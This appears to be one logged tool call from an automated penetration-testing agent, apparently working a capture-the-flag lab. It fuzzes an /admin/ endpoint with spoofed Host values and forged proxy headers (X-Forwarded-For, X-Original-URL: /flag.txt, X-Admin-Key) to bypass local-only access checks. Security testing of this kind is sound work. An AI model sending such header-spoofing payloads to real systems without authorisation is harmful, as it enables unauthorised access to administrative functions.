# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 /admin/ 是否按 Host/代理头判定本地访问以渲染真实内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":900,"max-requests":14,"method":"GET","packet":"GET /admin/ HTTP/1.1\r\nHost: {{params::row(h)}}\r\nUser-Agent: Mozilla/5.0\r\n{{params::row(x)}}\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"h":["localhost","127.0.0.1","admin","internal","localhost:33085","127.0.0.1:33085","xbow"],"x":["X-Forwarded-For: 127.0.0.1","Forwarded: for=127.0.0.1","X-Real-IP: 127.0.0.1","X-Original-URL: /flag.txt","X-Rewrite-URL: /flag.txt","X-Forwarded-Host: localhost","X-Admin-Key: admin"]}},"identifier":"admin_host_header_variants"}
```

